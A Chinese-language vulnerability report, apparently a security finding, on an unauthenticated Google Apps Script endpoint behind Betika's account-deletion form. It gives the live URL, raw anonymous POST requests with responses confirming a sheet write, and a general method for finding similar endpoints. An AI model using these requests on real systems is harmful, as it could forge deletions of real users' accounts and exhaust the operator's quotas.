# Betika 账户注销 Apps Script 后端未鉴权（可任意提交）

## 结论
`gSheetScriptUrl` 指向的 Google Apps Script Web App 部署为 **Anyone（匿名可执行）**，`doPost` 内**服务端零校验**：
- 不校验 Google 登录态 / OAuth token；
- 不校验来源（`Access-Control-Allow-Origin: *`，任意站点可跨源提交）；
- 不校验「提交手机号 == 当前登录账号」——该规则只存在于前端 `src/views/.../DeleteAccount.vue`；
- 无验证码、无频率限制、无签名。

匿名 POST 即被受理并 append 到运营方 Google Sheet，回显 `{"result":"success","row":838023}`（同表累计约 83.8 万行）。

## 来源定位
前端 sourcemap / bundle 中搜 `gSheetScriptUrl`、`script.google.com/macros/s/`、`formUrl`、`sheetUrl`。
本例 URL：
`https://script.google.com/macros/s/AKfycby0CmlVN2aiIIbWuiwSf9DyiGY0Uz32rafNXsK0_mloSHPs2HkpaAIHGqY5tjuS6M2k/exec`

## 复现（原始取证）
### 1) 匿名 GET —— 证明部署访问级别
```http
GET /macros/s/AKfycby0CmlVN2aiIIbWuiwSf9DyiGY0Uz32rafNXsK0_mloSHPs2HkpaAIHGqY5tjuS6M2k/exec HTTP/2
Host: script.google.com
User-Agent: <任意>

HTTP/2 200
content-type: text/html; charset=utf-8

<html><head><title>Salah</title></head>... Salah Fungsi skrip tidak ditemukan: doGet
```
判据：**没有** 302 到 `accounts.google.com` ⇒ 匿名可执行；只是脚本未定义 `doGet`。

### 2) 匿名 multipart POST —— 证明 doPost 被执行
```http
POST /macros/s/AKfycby0CmlVN2aiIIbWuiwSf9DyiGY0Uz32rafNXsK0_mloSHPs2HkpaAIHGqY5tjuS6M2k/exec HTTP/2
Host: script.google.com
Content-Type: multipart/form-data; boundary=----X

------X
Content-Disposition: form-data; name="Timestamp"

2026-11-12T00:00:00Z
------X
Content-Disposition: form-data; name="Full_Names"

ZZTEST-SENTINEL
------X
Content-Disposition: form-data; name="Account_Number"

000000000000
------X
Content-Disposition: form-data; name="ID_Number"

TEST-0000000
------X
Content-Disposition: form-data; name="Reason"

ZZTEST sentinel security check - no action required
------X--
```
回包：
```http
HTTP/2 302
access-control-allow-origin: *
content-type: application/binary
content-length: 0
location: https://script.googleusercontent.com/macros/echo?user_content_key=AUkAhnRq…&lib=…
```

### 3) GET 回跳地址 —— 写入确认
```
HTTP/2 200
content-type: application/json; charset=utf-8
content-length: 33

{"result":"success","row":838023}
```

## 判据汇总
| 现象 | 结论 |
|---|---|
| GET → 302 accounts.google.com | 部署非匿名，此路不通 |
| GET → 200 + “Fungsi skrip tidak ditemukan: doGet” | 匿名部署，仅缺 doGet |
| POST → 302 到 script.googleusercontent.com/macros/echo | doPost 已执行 |
| echo → `{"result":"success","row":N}` | 已落库，N 为 Sheet 行号 |
| `Access-Control-Allow-Origin: *` | 任意站点可跨源伪造提交 |

## 影响
- 以任意姓名 / 任意手机号 / 任意证件号批量伪造注销申请；
- 真实用户被误注销、会话与余额受影响；
- 运营方工单 Sheet 被污染，客户 PII 字段可被任意写入；
- Apps Script 每日配额（UrlFetch/执行时长/邮件）可被打满，导致真实用户提交失败（DoS）。

## 通用化
任何「前端直接 POST Apps Script + 部署为 Anyone」的表单同一模式：
1. 从前端 bundle/sourcemap grep `script.google.com/macros/s/`、`gSheetScriptUrl`、`formUrl`、`sheetUrl`、`action=`；
2. 匿名 GET `/exec` 看是否 302 到 Google 登录；
3. 按前端字段名 multipart POST，取 302 Location 再 GET，看 `{"result":"success",...}`。

## 约束
- 只提交可识别哨兵值（如 `ZZTEST-SENTINEL`），不要把真实用户号码写进去；
- 批量验证控制在个位数请求，避免打满商家配额影响业务。